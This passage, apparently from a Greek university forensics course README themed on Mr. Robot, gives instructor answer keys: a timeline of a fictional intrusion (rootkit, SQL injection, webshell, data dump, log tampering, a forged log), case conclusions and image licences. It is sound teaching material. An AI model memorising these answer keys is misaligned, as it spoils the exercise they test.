- Η **198.51.100.84** (Colby) εμφανίζεται **μόνο** στις δύο γραμμές του `cs30_conn.log` που άλλαξε ο ealderson.

Συμπέρασμα: πίσω και από το CS30 και από την επίθεση στον web server βρίσκεται η fsociety. Η κατηγορία κατά του Colby στηρίζεται σε **κατασκευασμένα στοιχεία**.
</details>

#### Ερ. 3.15 Φτιάξτε ενιαίο χρονολόγιο (UTC) για την 2/4 και τη νύχτα 14→15/4.

<details>
<summary>Λύση</summary>

| UTC | Σύστημα | Γεγονός |
|---|---|---|
| 04-02 11:49:31 / :40 | CS30 System 7045 | ecorpdiag.sys (driver) + WinHelperSvc (svchost32.exe) |
| 04-02 11:52:14 | CS30 Security 1102 | ο svc_backup καθαρίζει το Security log |
| 04-02 11:54:03 / :12 | CS30 4720 / 4732 | ecorp_sync → Administrators |
| 04-15 03:55 – 04:40 | web01 / fw01 | DDoS (418 IP, 3.210 × 503, SYN cookies) |
| 04-15 04:06:20 | fw01 | CS30 → 203.0.113.22:443 (C2) |
| 04-15 04:11 – 04:13 | web01 Apache/MySQL | SQLi με sqlmap από 203.0.113.22 |
| 04-15 04:19:58 – 04:27 | web01 | είσοδος admin → webshell ir_banner.php → mysqldump customer_accounts |
| 04-15 04:29:51 – 04:36 | web01 auth | SSH deploy → sysbackup (sudo), κλειδί SSH, cron, εξαγωγή με scp |
| 04-15 05:42:18 | CS30 4624/4672 | RDP ALLSAFE\ealderson από 10.20.1.45 |
| 04-15 05:58:03 | fw01 | CS30 → 203.0.113.22:443 (το log του CS30 γράφει «198.51.100.84») |
| 04-15 06:17 | CS30 4688 / 7036 | stop/delete του rootkit |
| 04-15 06:20 – 06:29 | CS30 4688/4663 | αλλαγή cs30_conn.log και readme + timestomp |
| 04-15 06:30:21 | CS30 1074 | επανεκκίνηση από τον ealderson |

**Τι δεν αποδεικνύουν τα logs μόνα τους:** την πρώτη είσοδο στο CS30 (σβήστηκε με το 1102), και ποιο πρόσωπο κρύβεται πίσω από την 203.0.113.22. Για αυτό χρειάζονται το EV01 και το EV02. Μένει επίσης να ελεγχθεί αν ο λογαριασμός `svc_backup` είχε διαρρεύσει από άλλο σύστημα.
</details>

---

## Η συνολική εικόνα

<details>
<summary>Υποδειγματικό συμπέρασμα (για διδάσκοντες)</summary>

Ο χρήστης `elliot` («samsepi0l» / «Sam Sepiol») του FSOC-ARCADE-02 είναι μέλος της fsociety. Τα artifacts δείχνουν ότι:
1. **Παραποίησε την απόδοση ευθύνης** προς τον Terry Colby, ενώ ερευνούσε το CS30 για λογαριασμό της Allsafe. Η πραγματική IP ήταν η 203.0.113.22, το arcade της fsociety.
2. Επισκέφθηκε το Steel Mountain στις 28/4 ως Sam Sepiol και τοποθέτησε ένα Raspberry Pi στον ελεγκτή κλιματισμού.
3. Συνεργάστηκε με την Dark Army (WR), που ανέλαβε την κρυπτογράφηση στις 9/5.
4. Προσπάθησε να σβήσει τα ίχνη του: διαγραφές, wevtutil, αρχείο hosts, Clear-History.

Στις 9/5, στις 21:58:40 EDT, το laptop έστειλε στο Pi την εντολή override. Το Vault B ζεστάθηκε από 18 °C σε 73 °C με τους συναγερμούς σβηστούς. Παράλληλα, η IP της fsociety (203.0.113.22) συνδέει το laptop με το rootkit στο CS30, με το SQL injection και την κλοπή δεδομένων από τον web server της E Corp, και με το πλαστό log που έδειχνε τον Colby.

**Τι δεν αποδεικνύουν τα τεκμήρια:**
- Ποιος πληκτρολογούσε φυσικά στο laptop. Ο λογαριασμός ήταν σε κοινόχρηστο μηχάνημα του arcade.
- Τι ακριβώς έκανε το `fuxsocy_cfg.exe`. Το εκτελέσιμο δεν υπάρχει στα τεκμήρια.
- Τι περιείχε η κίνηση Tor και VPN, και πώς έγινε το «broadcast».
- Πώς έγινε η πρώτη είσοδος στο CS30 (σβήστηκε με το 1102), και αν ο `svc_backup` διέρρευσε από άλλο σύστημα.
</details>

---

## Αρχεία, περιορισμοί και άδειες

### Περιεχόμενα φακέλου

```
evidence/      EV01 (.E01, .E01.txt), EV02 (.pcap), EV03_logs/ (CS30, ecorp-web01, ecorp-fw01)
screenshots/   N* FTK Imager · A* Autopsy · T* regipy/7-Zip/CLI · P* Wireshark/tshark · L* Event Viewer/Get-WinEvent/grep · W* web (ARG)
generator/     scripts σε Python 3.11 που παρήγαγαν τα τεκμήρια: build_case.py, gen_hives.py, gen_pcap.py, gen_logs.py, evtx_writer.py, ...
```

Η ακατέργαστη εικόνα `EV01_FSOC-ARCADE-02.dd` (512 MB) ξεπερνά το όριο μεγέθους αρχείου του GitHub, γι' αυτό βρίσκεται στον [φάκελο SharePoint του μαθήματος](https://ioniogr0-my.sharepoint.com/:f:/g/personal/skaragiannis_ionio_gr/IgDik8sm-8NGSJ33ez51rbHoAYAlfslM1x5Vl6hu_-RWVr0?e=DPzvTp). Δεν τη χρειάζεστε: το E01 αυτού του φακέλου περιέχει τα ίδια δεδομένα δίσκου (ίδιο MD5/SHA1). Αν θέλετε ακατέργαστη εικόνα, ανοίξτε το E01 στο FTK Imager και επιλέξτε *File → Export Disk Image → Raw (dd)*.

### Γνωστοί περιορισμοί

- Ο δίσκος είναι **FAT32**, όχι NTFS. Έτσι η εικόνα έμεινε αρκετά απλή ώστε να παραχθεί ολόκληρη σε Python. Σημαίνει επίσης ότι στο EV01 δεν υπάρχουν $MFT, prefetch ή EVTX.
- Τα `.evtx` του EV03 γράφτηκαν με δικό μας writer BinXML. Ελέγχθηκαν με το **Event Viewer** και το **PowerShell `Get-WinEvent`** (δηλαδή το API των Windows). Η βιβλιοθήκη *python-evtx* τα διαβάζει μόνο εν μέρει, οπότε προτιμήστε Event Viewer, `Get-WinEvent` ή EvtxECmd.
- Οι φωτογραφίες έχουν ελεύθερη άδεια (βλ. παρακάτω). Τα μεταδεδομένα EXIF/GPS προστέθηκαν για το σενάριο.

### Άδειες εικόνων

**Φωτογραφίες μέσα στο EV01 (Wikimedia Commons).** Οι φωτογραφίες σμικρύνθηκαν και τους προστέθηκαν **φανταστικά** μεταδεδομένα EXIF/GPS. Δεν απεικονίζουν πρόσωπα ή σκηνές της σειράς.

| Αρχείο στο EV01 | Πρωτότυπο | Δημιουργός | Άδεια |
|---|---|---|---|
| `IMG_20150416_231402.jpg` | [New York City Subway Train Interior](https://commons.wikimedia.org/wiki/File:New_York_City_Subway_Train_Interior.jpg) | Arandomphotographer | CC BY 4.0 |
| `IMG_20150418_201733.jpg` | [The Midway, Coney Island, Night View, From the Wonder Wheel](https://commons.wikimedia.org/wiki/File:The_Midway,_Coney_Island,_Night_View,_From_the_Wonder_Wheel_(3897789133).jpg) | Tony Fischer | CC BY 2.0 |
| `IMG_20150419_101120.jpg` | [Coney Island Boardwalk 1](https://commons.wikimedia.org/wiki/File:Coney_Island_Boardwalk_1.jpg) | Rhododendrites | CC BY-SA 4.0 |
| `IMG_20150426_213302.jpg` | [Raspberry Pi 2 Model B v1.1 top](https://commons.wikimedia.org/wiki/File:Raspberry_Pi_2_Model_B_v1.1_top_new_(bg_cut_out).jpg) | Multicherry | CC BY-SA 4.0 |
| `IMG_20150428_142611.jpg` | [Magnetic tape library at USDA](https://commons.wikimedia.org/wiki/File:Magnetic_tape_library_at_USDA.jpg) | U.S. Department of Agriculture | Public domain |
| `IMG_20150503_090144.jpg` | [Carassius auratus auratus (goldfish) 2](https://commons.wikimedia.org/wiki/File:Carassius_auratus_auratus_(goldfish)_2.jpg) | James St. John | CC BY 2.0 |
| `IMG_20150509_225807.jpg` | [Times Square 20190726](https://commons.wikimedia.org/wiki/File:Times_Square_20190726.jpg) | Nkon21 | CC BY-SA 4.0 |

Οι τροποποιημένες εκδόσεις έργων CC BY-SA διατίθενται με την ίδια άδεια.

**Συνθετικές εικόνες.** Η κάρτα επισκέπτη του Steel Mountain, η κάρτα microSD «STLMTN», η κάτοψη (`eps1.4_3xpl0its.wmv`), το whiteboard «DAY ZERO» και το `fsociety_broadcast_v3.png` σχεδιάστηκαν με κώδικα (Python/PIL) για την άσκηση. Είναι πρωτότυπες και δεν αντιγράφουν λογότυπα, χαρακτήρες ή καρέ της σειράς.

**Στιγμιότυπα ιστοσελίδων (`screenshots/W*`, για τις ερωτήσεις ARG).**
- `W01`: χάρτης © OpenStreetMap contributors (ODbL).
- `W02`–`W04`: Wikipedia (CC BY-SA 4.0): «Wonder Wheel», «List of Mr. Robot episodes», «Mr. Robot».
- `W05`: σύντομο απόσπασμα από άρθρο του Untapped New York για τις τοποθεσίες γυρισμάτων, χωρίς τις εικόνες. Χρησιμοποιείται μόνο για επαλήθευση της απάντησης.

**Η σειρά.** Το *Mr. Robot* είναι © Universal Content Productions / USA Network. Το υλικό αυτό είναι ανεπίσημο, μη εμπορικό εκπαιδευτικό υλικό εμπνευσμένο από τη σειρά και δεν συνδέεται με τους δημιουργούς της.
